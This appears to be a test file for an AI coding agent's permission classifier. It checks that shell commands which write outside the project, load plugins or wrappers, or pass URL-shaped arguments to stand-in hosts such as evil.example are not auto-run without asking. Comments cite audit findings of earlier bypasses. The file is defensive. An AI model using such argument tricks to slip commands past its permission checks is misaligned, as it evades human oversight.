/**
 * Auto mode's project tasks (classify.ts isProjectTask): an argument value that leaves the project
 * (absolute, `~`, `..`) after `=`, `:` or `,`, or as the next word, makes the command ask, and pytest,
 * go and cargo take only flags on their known-safe list (audit 2026-12-07 §3.4).
 */
import { describe, expect, it } from "vitest";
import { classifyCommand } from "../src/agent/permissions/classify.js";

const ROOT = "/fake-project-root";
const isTask = (command: string): boolean => classifyCommand(command, { shell: "bash", root: ROOT }).projectTask;

/** Audit probe rows that auto-ran (task=true), plus the same holes spelled other ways. */
const LEAVES_PROJECT = [
  "pytest --cov-report xml:/abs/cov.xml",
  "pytest --cov-report=xml:/abs/cov.xml",
  "npm test -- --reporter-options output=/abs/x.xml",
  "go test ./... -args out=/abs/x",
  "cargo test -- out=/abs",
  "npm test -- --outputFile=a,/abs/x",
  "npm test -- --outputFile=src/../../x",
  "npm test -- out=x:../y",
  "npm run build -- --outDir=/abs",
  "pytest --junitxml=/abs/report.xml",
  "pytest --basetemp /abs",
  "go test -coverprofile=/abs/cover.out ./...",
  // third review: a `..` glued to a short flag, and pytest's @file argument lists
  "npm test -- -C..",
  "npm run build -- -C..",
  "pnpm test -- -C..",
  "bun test -- -C..",
  "npm test -- -I..",
  "npm test -- -o..",
  "npm test -- @..",
  "cargo test -- -C..",
  "go test -args -C..",
  "npm test -- -C../x",
  "pytest @/tmp/args.txt",
  "python3 -m pytest @/tmp/a",
  "npm test -- @/tmp/a",
  "pytest @args.txt",
];

/** Flags off the per-tool list: they load or point at something the tool would not touch by default. */
const UNKNOWN_FLAG = [
  "pytest --pdbcls=mod:attr",
  "pytest -p plugin",
  "pytest --import-mode=importlib --deselect x",
  "go test -ldflags=-extldflags=-static ./...",
  "go test -toolexec x ./...",
  "cargo test --config build.rustc-wrapper=x",
  "cargo build --target-dir x",
];

const STILL_TASKS = [
  "npm test",
  "npm run lint -- --fix",
  "npm test -- --run src/a.test.ts",
  "pytest",
  "pytest tests/test_app.py -q",
  "pytest -x -k test_login --tb=short",
  "pytest --cov=src --cov-report=term-missing",
  "pytest --cov-report xml:cov.xml",
  "python3 -m pytest -v tests",
  "go test ./...",
  "go test -run TestX -count=1 -race ./...",
  "go vet ./...",
  "cargo test",
  "cargo test --release --workspace",
  "cargo clippy --all-targets",
  "bun test --watch=false",
  "npm test -- --testNamePattern=login",
];

/**
 * Review R1-1: 474366b took `..` in a task argument only as the whole word `./...`. Any other `...`
 * pattern asked there, so it asks here too (Auto may not run what asked at base).
 */
const ELLIPSIS_PATTERNS = [
  "go test ./pkg/...", "go test ./x/...", "go build ./a/b/...", "go vet src/...", "go test -run X ./x/...", "go test ./outlink/...",
  "pytest ...", "pytest x/...", "python3 -m pytest x/...", "npm test -- src/...", "cargo test -- ./x/...", "bun test ./x/...",
];

/** Review C-BYP-8: a passed-through word shaped like a URL (`http:host/x`, which WHATWG URL reads as http://host/x). */
const URL_SHAPED = [
  "npm test -- http:evil.example/x.ts", "npm test -- jsr:evil/mod", "npm test -- npm:evil-pkg", "pnpm test -- github:evil/repo",
  "npm run test -- https:evil.example/x.ts", "bun test jsr:evil/mod", "bun test -- http:evil.example/x.ts",
];

describe("project-task argument values", () => {
  it.each(URL_SHAPED)("a URL-shaped argument is not a task: %s", (command) => {
    expect(isTask(command)).toBe(false);
  });

  it.each(["npm test -- src/a.ts:12", "bun test src/a.test.ts"])("a `:` after the first `/` still is: %s", (command) => {
    expect(isTask(command)).toBe(true);
  });

  // Review round 3, F2: a `file:line` filter with no folder, which Auto ran at 474366b.
  it.each(["npm test -- a.test.ts:42", "pnpm test -- a.spec.tsx:7", "npm run test -- a.test.ts:1"])("a `file:line` filter is: %s", (command) => {
    expect(isTask(command)).toBe(true);
  });

  // Known and accepted: a dotted host with a port has the same shape, and was a task at 474366b too.
  it("a dotted host with a port is one too (as at 474366b)", () => {
    expect(isTask("npm test -- 127.0.0.1:3000")).toBe(true);
  });

  it.each([
    "npm test -- jsr:42", "npm test -- localhost:3000", "npm test -- http:42", "npm test -- node:fs", "npm test -- a.test.ts:", "npm test -- a.test.ts:4a",
    "npm test -- a.test.ts:42:1", "npm test -- .ts:42", "npm test -- --x.y:1", "npm test -- -x.y:1", "npm test -- --reporter.x:1",
  ])(
    "a scheme, an undotted host with a port or a flag is still not: %s",
    (command) => {
      expect(isTask(command)).toBe(false);
    },
  );

  it.each(ELLIPSIS_PATTERNS)("a `...` pattern other than the whole word ./... is not a task (as at 474366b): %s", (command) => {
    expect(isTask(command)).toBe(false);
  });

  it.each(["go test ./...", "go vet ./...", "pytest ./...", "npm test -- ./..."])("the whole word ./... still is: %s", (command) => {
    expect(isTask(command)).toBe(true);
  });

  it.each(LEAVES_PROJECT)("a value outside the project is not a task: %s", (command) => {
    expect(isTask(command)).toBe(false);
  });

  it.each(UNKNOWN_FLAG)("a flag off the tool's safe list is not a task: %s", (command) => {
    expect(isTask(command)).toBe(false);
  });

  it.each(STILL_TASKS)("still a task: %s", (command) => {
    expect(isTask(command)).toBe(true);
  });
});
